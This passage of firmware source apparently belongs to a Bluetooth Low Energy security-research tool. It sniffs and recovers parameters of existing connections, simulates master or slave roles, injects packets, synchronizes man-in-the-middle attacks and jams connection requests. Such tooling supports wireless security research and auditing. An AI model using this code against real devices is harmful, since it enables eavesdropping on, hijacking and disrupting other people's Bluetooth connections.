	// Indicate that it is a master to slave packet in the direction field
	pkt->updateSource(DIRECTION_MASTER_TO_SLAVE);
}


void BLEController::slavePacketProcessing(BLEPacket *pkt) {
	// Update slave's last timestamp and control flow counters
	this->lastSlaveTimestamp = pkt->getTimestamp();
	this->updateSlaveSequenceNumbers(pkt->extractSN(),pkt->extractNESN());

	// Indicate that it is a master to slave packet in the direction field
	pkt->updateSource(DIRECTION_SLAVE_TO_MASTER);
}

void BLEController::connectionSynchronizationProcessing(BLEPacket *pkt) {
	// If we are not synchronized, we assume it is a Master packet
	if (!this->sync) {
		// Indicate that the sniffer is now synchronized
		this->sync = true;

		// Process the packet as a master's packet
		this->masterPacketProcessing(pkt);

		// Update the anchor point
		this->setAnchorPoint(pkt->getTimestamp());
	}
	else {
		int32_t relativeTimestamp = (int32_t)(pkt->getTimestamp() - this->lastAnchorPoint);
		if (relativeTimestamp < 100) {
		// If we received the packet before anchorPoint us, it's a master packet

			// Process the packet as a master's packet
			this->masterPacketProcessing(pkt);

			// Update the anchor point
			this->setAnchorPoint(pkt->getTimestamp());
		}
		else if (relativeTimestamp >= 100 && relativeTimestamp < 600) {
		// If we received the packet between anchorPoint + 100us and anchorPoint + 600 us, it's a slave packet
			if (this->controllerState != SIMULATING_SLAVE) {
				this->slavePacketProcessing(pkt);
			}
			else {
				this->masterPacketProcessing(pkt);
			}
		}
	}
}

void BLEController::attackSynchronizationProcessing(BLEPacket *pkt) {
	int32_t relativeTimestamp = (int32_t)(pkt->getTimestamp() - this->lastAnchorPoint);
	if (this->controllerState == INJECTING_TO_MASTER) {
		/*if (pkt->isEncryptionRequest()) {
			this->attackStatus.injecting = true;
		}*/
		//this->attackStatus.payload[0] = (this->attackStatus.payload[0] & 0xF3) | (this->simulatedSlaveSequenceNumbers.nesn  << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3); // MD = 1
		//this->radio->updateTXBuffer(this->attackStatus.payload,this->attackStatus.size);
	}
	if (relativeTimestamp > 2*1250) {
	// If we received the packet after anchorPoint + 2*1250 us, it's a slave packet in response to our fake master packet
		this->slavePacketProcessing(pkt);

		if (this->controllerState == SYNCHRONIZING_MASTER) {
			// If we are synchronizing as master, set the new anchor point
			this->lastMasterTimestamp = pkt->getTimestamp() - 350;
			this->setAnchorPoint(this->lastMasterTimestamp);

			// Switch state to simulating master
			this->controllerState = SIMULATING_MASTER;
		}
		else if (this->controllerState == SYNCHRONIZING_MITM) {
			// If we are synchronizing to perform a MiTM, switch state to performing MiTM
			this->controllerState = PERFORMING_MITM;
		}
	}
}

void BLEController::masterSimulationControlFlowProcessing(BLEPacket *pkt) {
	// If the SN of the received packet is equals to our nesn, the slave transmits a new data
	if (this->simulatedMasterSequenceNumbers.nesn == pkt->extractSN()) {
		// Increment the local nextExpectedSeqNum counter
		this->simulatedMasterSequenceNumbers.nesn = (this->simulatedMasterSequenceNumbers.nesn + 1) % 2;
	}
	// If the NESN of the received packet is different than our sn, the slave acknowledged our packet
	if (this->simulatedMasterSequenceNumbers.sn != pkt->extractNESN()) {
		// Increment the local sequenceNumber counter
		this->simulatedMasterSequenceNumbers.sn = (this->simulatedMasterSequenceNumbers.sn + 1) % 2;

		// We can indicate that our packet has been transmitted
		if (!this->masterPayload.transmitted) {
			this->masterPayload.lastTransmitInstant = this->connectionEventCount;
			this->masterPayload.transmitted = true;
		}

		// Retransmit the packet if we didn't got a response (if needed !) after 10 connection events
		if (this->masterPayload.transmitted && BLEPacket::needResponse(this->masterPayload.payload, this->masterPayload.size) && !this->masterPayload.responseReceived) {
			if (pkt->extractPayloadLength() > 2) {
				this->masterPayload.responseReceived = true;
			}
			else if (this->connectionEventCount >= this->masterPayload.lastTransmitInstant + 10) {
				this->masterPayload.responseReceived = false;
				this->masterPayload.transmitted = false;
			}
		}
	}
	if (this->mdSequence && this->mdCount > 0) {
			nrf_delay_us(60);
			this->temporaryPayload.payload[0] = (0x01 & 0xF3) | (this->simulatedMasterSequenceNumbers.nesn  << 2) | (this->simulatedMasterSequenceNumbers.sn << 3) | (1 << 4);
			this->temporaryPayload.payload[1] = 0x00;
			this->temporaryPayload.size = 2;
			this->simulatedMasterSequenceNumbers.sn = (this->simulatedMasterSequenceNumbers.sn + 1) % 2;
			this->simulatedMasterSequenceNumbers.nesn = (this->simulatedMasterSequenceNumbers.nesn + 1) % 2;
			this->radio->send(this->temporaryPayload.payload, this->temporaryPayload.size, BLEController::channelToFrequency(this->channel), this->channel);
			this->mdCount--;
	}
}

void BLEController::roleSimulationProcessing(BLEPacket* pkt) {
	int32_t relativeTimestamp = (int32_t)(pkt->getTimestamp() - this->lastAnchorPoint);

	// If we received a master packet and we have to simulate the slave role
	if (
			pkt->getSource() == DIRECTION_MASTER_TO_SLAVE &&
			(this->controllerState == SIMULATING_SLAVE || this->controllerState == PERFORMING_MITM)
	) {
		// Call the slave callback
		this->slaveRoleCallback(pkt);

		// Update the connection handle
		pkt->setConnectionHandle(0);
	}
	// If we received the packet after anchorPoint + 2*1250 us in MiTM mode, it's a slave packet in response to our fake master packet
	else if (relativeTimestamp > 2*1250 && this->controllerState == PERFORMING_MITM) {
		// Exit the slave mode temporarily
		this->exitSlaveMode();

		this->slavePacketProcessing(pkt);

		// Perform the control flow operations
		this->masterSimulationControlFlowProcessing(pkt);
	}
	// If we are simulating a master
	else if (this->controllerState == SIMULATING_MASTER) {
		this->slavePacketProcessing(pkt);

		// Calculate our last transmitted packet size
		uint32_t lastTransmittedPacketDuration = 0;
		if (this->masterPayload.transmitted) {
			lastTransmittedPacketDuration = 80;
		}
		else {
			lastTransmittedPacketDuration = 8 * (this->masterPayload.size + BLE_1MBPS_PREAMBLE_SIZE + ACCESS_ADDRESS_SIZE + CRC_SIZE);
		}
		if (this->packetCount == 1) {
			// Update the anchor point according to our own packet size
			this->setAnchorPoint(pkt->getTimestamp() - BLE_IFS - lastTransmittedPacketDuration);
		}
		// Perform the control flow operations
		this->masterSimulationControlFlowProcessing(pkt);
	}
}


void BLEController::connectionPacketProcessing(BLEPacket *pkt) {
	// Increment the packet counter
	this->packetCount++;


	if (this->controllerState == CONNECTION_INITIATION) {
		this->connectionInitiationConnectedProcessing(pkt);
	}
	else if (this->controllerState == CONNECTION_INITIATION_SLAVE) {
		this->connectionInitiationConnectedSlaveProcessing(pkt);
	}
	else {
		// Process packets related to connection management (requiring a fast processing)
		this->connectionManagementProcessing(pkt);

		// Process packets to manage sniffer synchronization
		this->connectionSynchronizationProcessing(pkt);

		// If we are in an attack synchronization, run the corresponding processing
		if (this->controllerState == SYNCHRONIZING_MITM || this->controllerState == SYNCHRONIZING_MASTER || this->controllerState == INJECTING_TO_MASTER) {
			this->attackSynchronizationProcessing(pkt);
		}
		// If we are in a role simulation, run the corresponding processing
		else if (
			this->controllerState == SIMULATING_MASTER ||
			this->controllerState == SIMULATING_SLAVE ||
			this->controllerState == PERFORMING_MITM
		) {
			this->roleSimulationProcessing(pkt);
		}
	}

	/* Send packet to host if conditions are met (not a retransmitted packet and exclude empty packets if required). */
	if (!this->centralRetransmission && (pkt->extractPayloadLength() > 0 || this->emptyTransmitIndicator)) {
		this->addPacket(pkt);
	}
}

void BLEController::advertisementPacketProcessing(BLEPacket *pkt) {
    
    /* Consider our previous pending TX PDU sent. */
    if (this->pending_txpdu != NULL) {
        free(this->pending_txpdu);
        this->pending_txpdu = NULL;
        this->pending_txpdu_length = 0;
    }

	// If the packet doesn't match the filter, drop it
	if (this->softwareFilterEnabled && !pkt->checkAdvertiserAddress(this->filter)) return;

	if (this->controllerState == CONNECTION_INITIATION) {
		this->connectionInitiationAdvertisementProcessing(pkt);
	}

	else if (this->controllerState == SCANNING) {
		this->advertisementScanningProcessing(pkt);
	}

	else if (this->controllerState == ADVERTISING) {
		if (pkt->extractAdvertisementType() == SCAN_REQ) {
			nrf_delay_us(60);
			BLEPacket::forgeScanResponse(&this->pending_txpdu, &this->pending_txpdu_length, this->own.bytes, this->ownRandom, this->advertisingData.scanData, this->advertisingData.scanDataSize, (pkt->getPacketBuffer()[4] & 0x80) >> 7);
			this->radio->send(this->pending_txpdu, this->pending_txpdu_length, BLEController::channelToFrequency(this->channel), this->channel);
			nrf_delay_us(8*(this->pending_txpdu_length+4+3));
		}
		else if (pkt->extractAdvertisementType() == CONNECT_REQ) {
			if (this->follow) {
				this->releaseTimers();

				// Start following the connection
				this->followConnection(
                    (pkt->extractChSel()==1)?CSA2:CSA1,
					pkt->extractHopInterval(),
					pkt->extractHopIncrement(),
					pkt->extractChannelMap(),
					pkt->extractAccessAddress(),
					pkt->extractCrcInit(),
					pkt->extractSCA(),
					pkt->extractLatency(),
                    pkt->extractWindowOffset(),
                    pkt->extractWindowSize()
				);

                /* Save advertiser address and switch to connection initiation state. */
				pkt->extractAdvertiserAddress(this->connectionInitiationData.responder.bytes, &this->connectionInitiationData.responderRandom);
				this->controllerState = CONNECTION_INITIATION_SLAVE;

                /* Reset SN/NESN. */
                this->updateMasterSequenceNumbers(pkt->extractSN(), pkt->extractNESN());
                this->updateSimulatedSlaveSequenceNumbers(0, 1);

                /* Prepare an empty TX PDU (first answer). */
                uint8_t empty_pdu[] = {0x05, 0x00};
                this->radio->updateTXBuffer(empty_pdu, 2);
                
                /* Put radio in slave mode. */
                this->enterSlaveMode();
            }
		}
		pkt->updateSource(DIRECTION_UNKNOWN);
		this->addPacket(pkt);

	}

	else if (this->controllerState == SNIFFING_ADVERTISEMENTS) {
		this->advertisementSniffingProcessing(pkt);
	}

	else if (this->controllerState == COLLECTING_ADVINTERVAL) {
		this->advertisingIntervalEstimationProcessing(pkt);
	}
}

void BLEController::accessAddressProcessing(uint32_t timestamp, uint8_t size, uint8_t *buffer, CrcValue crcValue, uint8_t rssi) {
    uint8_t candidate_pdu[2];
    uint32_t accessAddress = buffer[0] | (buffer[1] << 8) | (buffer[2] << 16) | (buffer[3] << 24);

    /* Dewhiten the two bytes following the candidate AA (BLE PDU header) */
    candidate_pdu[0] = buffer[4];
    candidate_pdu[1] = buffer[5];
    dewhiten_ble(candidate_pdu, 2, this->channel);

    /* If the dewhitened frame header may be an empty PDU header, add AA to our candidates. */
    if (is_access_address_valid(accessAddress) && (candidate_pdu[1] == 0) && ((candidate_pdu[0]&0x3)==1)) {
        if (this->isAccessAddressKnown(accessAddress)) {
            this->sendAccessAddressReport(accessAddress, timestamp, -1 * rssi);
        }
        else {
            this->addCandidateAccessAddress(accessAddress);
        }
    } else {
        /**
         * If not, try with same buffer after two bit shifts (right).
         * (algorithm from btlejack, inspired by MouseJack).
         **/
        for (int j=0; j<2; j++)
        {
            /* Shift right. */
            for (int i=0; i<9; i++)
                buffer[i] = buffer[i]>>1 | ((buffer[i+1]&0x01) << 7);

            /* Dewhiten candidate PDU. */
            candidate_pdu[0] = buffer[4];
            candidate_pdu[1] = buffer[5];
            dewhiten_ble(candidate_pdu, 2, this->channel);

            /* Check if PDU is the one expected. */
            accessAddress = buffer[0] | buffer[1]<<8 | buffer[2]<<16 | buffer[3]<<24;
            if (is_access_address_valid(accessAddress) && (candidate_pdu[1] == 0) && ((candidate_pdu[0]&0x3)==1)) {
                if (this->isAccessAddressKnown(accessAddress)) {
                    this->sendAccessAddressReport(accessAddress, timestamp, -1 * rssi);
                }
                else {
                    this->addCandidateAccessAddress(accessAddress);
                }
            }
        }
    }
}

void BLEController::crcInitRecoveryProcessing(uint32_t timestamp, uint8_t size, uint8_t *buffer, CrcValue crcValue, uint8_t rssi) {
		// If we got an empty packet, extract the CRC and reverse the CRCInit
		if ((buffer[0] & 0x3) == 1 && buffer[1] == 0x00) {
			uint32_t crc = buffer[2] | (buffer[3] << 8) | (buffer[4] << 16);
			uint32_t crcInit = reverse_crc_ble(crc, buffer, 2);


			if (this->crcInit != crcInit) {
				this->crcInit = crcInit;
				this->activeConnectionRecovery.validPacketOccurences = 0;
			}
			else {
				this->activeConnectionRecovery.validPacketOccurences++;
				if (this->activeConnectionRecovery.validPacketOccurences == 3) {
					this->sendExistingConnectionReport(this->accessAddress, this->crcInit, NULL, 0, 0);
					this->recoverChannelMap(this->accessAddress, this->crcInit);
					this->start();
				}
			}
		}
}
void BLEController::channelMapRecoveryProcessing(uint32_t timestamp, uint8_t size, uint8_t *buffer, CrcValue crcValue, uint8_t rssi) {
	if (crcValue.validity == VALID_CRC) {
		this->activeConnectionRecovery.validPacketOccurences++;
		this->discoveryTimer->update(4000000);
		this->hopToNextDataChannel();
	}
}

void BLEController::hopIntervalRecoveryProcessing(uint32_t timestamp, uint8_t size, uint8_t *buffer, CrcValue crcValue, uint8_t rssi) {
	if (crcValue.validity == VALID_CRC) {
		this->activeConnectionRecovery.validPacketOccurences++;
		if (this->activeConnectionRecovery.validPacketOccurences == 1) {
			this->activeConnectionRecovery.lastTimestamp = timestamp;
		}

		else if ((timestamp - this->activeConnectionRecovery.lastTimestamp) > 1250) {
			uint16_t hopInterval = (((timestamp - this->activeConnectionRecovery.lastTimestamp)/1250)/ 37);
            //uint16_t hopInterval = DIVIDE_ROUND((timestamp - this->activeConnectionRecovery.lastTimestamp)/1250, 37);
			if (this->hopInterval != hopInterval) {
				this->hopInterval = hopInterval;
				this->activeConnectionRecovery.numberOfMeasures = 0;
			}
			else {
				this->activeConnectionRecovery.numberOfMeasures++;
				if (this->activeConnectionRecovery.numberOfMeasures > 2) {
					this->hopInterval = this->hopInterval + 1; // hop interval seems too small by one
					this->sendExistingConnectionReport(this->accessAddress, this->crcInit, this->channelMap, this->hopInterval, 0);
					this->recoverHopIncrement(this->accessAddress, this->crcInit, this->channelMap, this->hopInterval);
				}
			}
			this->activeConnectionRecovery.validPacketOccurences = 0;
		}
	}
}
void BLEController::hopIncrementRecoveryProcessing(uint32_t timestamp, uint8_t size, uint8_t *buffer, CrcValue crcValue, uint8_t rssi) {
	if (crcValue.validity == VALID_CRC) {

		this->activeConnectionRecovery.validPacketOccurences++;
		if (this->channel == this->activeConnectionRecovery.firstChannel) {
			this->activeConnectionRecovery.lastTimestamp = timestamp;
			this->setChannel(this->activeConnectionRecovery.secondChannel);
		}
		else if (this->channel == this->activeConnectionRecovery.secondChannel) {
			//uint16_t interval = (((timestamp - this->activeConnectionRecovery.lastTimestamp)/1250) / this->hopInterval);
            uint16_t interval = DIVIDE_ROUND((timestamp - this->activeConnectionRecovery.lastTimestamp)/1250, this->hopInterval);
			uint8_t increment = this->activeConnectionRecovery.reverseLookUpTables[interval];
			if (increment > 0) {
				/* Save recovered increment. */
                this->updateHopIncrement(increment);
                //this->hopInterval++;

                /** 
                 * Follow connection (will tune on next channel and wait for
                 * a valid PDU.
                 **/

				this->followConnection(
                    CSA1,//this->csa,
					this->hopInterval,
					this->hopIncrement,
					this->channelMap,
					this->accessAddress,
					this->crcInit,
					20,
					6,
                    0,//this->hopInterval,
                    0xff
				);

                /* Send a report when everything has been set. */
				this->sendExistingConnectionReport(this->accessAddress, this->crcInit, this->channelMap, this->hopInterval, increment);

			}
			else {
				this->setChannel(this->activeConnectionRecovery.firstChannel);
			}
		}


	}
}

void BLEController::onReceive(uint32_t timestamp, uint8_t size, uint8_t *buffer, CrcValue crcValue, uint8_t rssi) {
	int32_t relativeTimestamp = (this->accessAddress != 0x8e89bed6 ? (int32_t)(timestamp - this->lastAnchorPoint) : 0);

	if (this->controllerState == SNIFFING_ACCESS_ADDRESS) {
		this->accessAddressProcessing(timestamp, size , buffer, crcValue, rssi);
	}
	else if (this->controllerState == RECOVERING_CRC_INIT) {
		this->crcInitRecoveryProcessing(timestamp, size, buffer, crcValue, rssi);
	}
	else if (this->controllerState == RECOVERING_CHANNEL_MAP) {
		this->channelMapRecoveryProcessing(timestamp, size, buffer, crcValue, rssi);
	}
	else if (this->controllerState == RECOVERING_HOP_INTERVAL) {
		this->hopIntervalRecoveryProcessing(timestamp, size, buffer, crcValue, rssi);
	}
	else if (this->controllerState == RECOVERING_HOP_INCREMENT) {
		this->hopIncrementRecoveryProcessing(timestamp, size, buffer ,crcValue, rssi);
	}
	else if (crcValue.validity == VALID_CRC) {
        /* Consider this packet as a new one. */ 
        this->centralRetransmission = false;

        /* 
         * When simulating a peripheral, we need to quickly handle PDU fetch and retransmission
         * so that if the processing code takes too much time, we set the TX buffer with at least
         * an empty PDU or a pending PDU, depending on the current state.
         *
         * We do this because radio has TX-after-RX state enabled, meaning it waits about 150us
         * before sending the content of its TX buffer.
         *
         * slaveRoleCallback was originally used for this, but since it is used when performing
         * MitM attacks, we thought it was smarter to do our own implementation to avoid any regression
         * or other issues that may have appeared due to unexpected behavior.
         */
        if (this->controllerState == SIMULATING_SLAVE) {
            uint8_t central_sn = (buffer[0] >> 3) & 1;
            uint8_t central_nesn = (buffer[0] >> 2) & 1;

            /* Determine if current packet has been retransmitted by central. */
            this->centralRetransmission = (central_sn != this->simulatedSlaveSequenceNumbers.nesn);

            /* If central's SN equals our NESN, we flip our NESN (central accept new data). */
            if (central_sn == this->simulatedSlaveSequenceNumbers.nesn) {
                this->simulatedSlaveSequenceNumbers.nesn = (this->simulatedSlaveSequenceNumbers.nesn + 1) % 2;
            }

            /* If central's NESN is different from our SN, our previous PDU has been successfully received. */
            if (central_nesn != this->simulatedSlaveSequenceNumbers.sn) {
                /* Update our current sequence number for the next transmission. */
                this->simulatedSlaveSequenceNumbers.sn = (this->simulatedSlaveSequenceNumbers.sn + 1) % 2;

                /* Mark current slave payload as transmitted. */
                if (this->slavePayload.loaded) {
                    this->slavePayload.transmitted = true;
                    this->slavePayload.loaded = false;
                }

                /* If a PDU is pending, load it into the TX buffer and mark it loaded. */
                if (!this->slavePayload.transmitted && !this->slavePayload.loaded) {
                    /* Update SN/NESN fields in PDU header. */
                    this->slavePayload.payload[0] = (this->slavePayload.payload[0] & 0xF3) | (this->simulatedSlaveSequenceNumbers.nesn << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3);

                    /* Writes PDU in radio's TX buffer. */
                    this->radio->updateTXBuffer(this->slavePayload.payload, this->slavePayload.size);

                    /* Mark current slave payload as loaded. */
                    this->slavePayload.loaded = true;
                } else {
                    /* No pending PDU, build and send an empty payload. */
                    uint8_t empty_pdu[2];
                    empty_pdu[0] = 0x01 | (this->simulatedSlaveSequenceNumbers.nesn << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3);
                    empty_pdu[1] = 0x00;
                    this->radio->updateTXBuffer(empty_pdu, 2);
                }

            } else {
                /* Refresh NESN for retransmission (patching Radio's TX Buffer). */
                uint8_t header = this->radio->txBuffer[0];
                header = (header & ~0x04) | (this->simulatedSlaveSequenceNumbers.nesn << 2);
                this->radio->txBuffer[0] = header;
            }
        }

        /* Process incoming packet. */
		BLEPacket *pkt = new BLEPacket(this->accessAddress,buffer, size,timestamp, relativeTimestamp, 0, this->channel,rssi, crcValue, this->getPhy());
		if (pkt->isAdvertisement()) {
			/* Every advertising-channel PDU type (ADV_IND, ADV_NONCONN_IND,
			 * SCAN_REQ/RSP, CONNECT_REQ, ...) carries at least a 6-byte
			 * address field, so a declared length below 6 can't be a real
			 * advertisement - it's noise (RF artifact, coincidental CRC
			 * match on a short/garbled reception, etc). Drop it instead of
			 * reporting a structurally-invalid PDU to the host. */
			if (pkt->extractPayloadLength() >= 6) {
				// If the packet is an advertisement, call onAdvertisementPacket method
				this->advertisementPacketProcessing(pkt);
			}
		}
		else {
			// If the packet is a connection packet, call onConnectionPacket
			if (this->sync) {
				this->checkSequenceReceptionTriggers(buffer, size);
			}
			this->connectionPacketProcessing(pkt);
		}
		// Delete the packet object if it is not NULL
		if (pkt != NULL) delete pkt;
	}
}

void BLEController::onJam(uint32_t timestamp) {
	if (this->controllerState == REACTIVE_JAMMING) {
	}
	else if (this->controllerState == JAMMING_CONNECT_REQ) {
		Core::instance->sendDebug("JAMMED !");
		NRF_RADIO->TASKS_STOP = 1;

		nrf_delay_us(1000);
		NRF_RADIO->TASKS_START = 1;
	}
}

void BLEController::onEnergyDetection(uint32_t timestamp, uint8_t value) {}

whad::ble::Phy BLEController::getPhy() {
    switch (this->radio->getPhy()) {
        case BLE_1MBITS:
            return whad::ble::Phy::LE1Mbit;

        case BLE_2MBITS:
            return whad::ble::Phy::LE2Mbit;

        default:
            return whad::ble::Phy::Undefined;
    }
}

void BLEController::onSent(uint32_t timestamp) {
    if ((this->controllerState == SCANNING) && this->activeScanning) {
        /* Scanning request has been sent. */
        this->scanReqSent = false;

        /* Stop timeout timer. */
        if (this->timeoutTimer != NULL) {
            this->timeoutTimer->stop();
        }
    }
}

void BLEController::scanReqFailed() {
    if ((this->controllerState == SCANNING) && this->activeScanning) {
        /* Scanning request has been sent. */
        this->scanReqSent = false;
    }
}
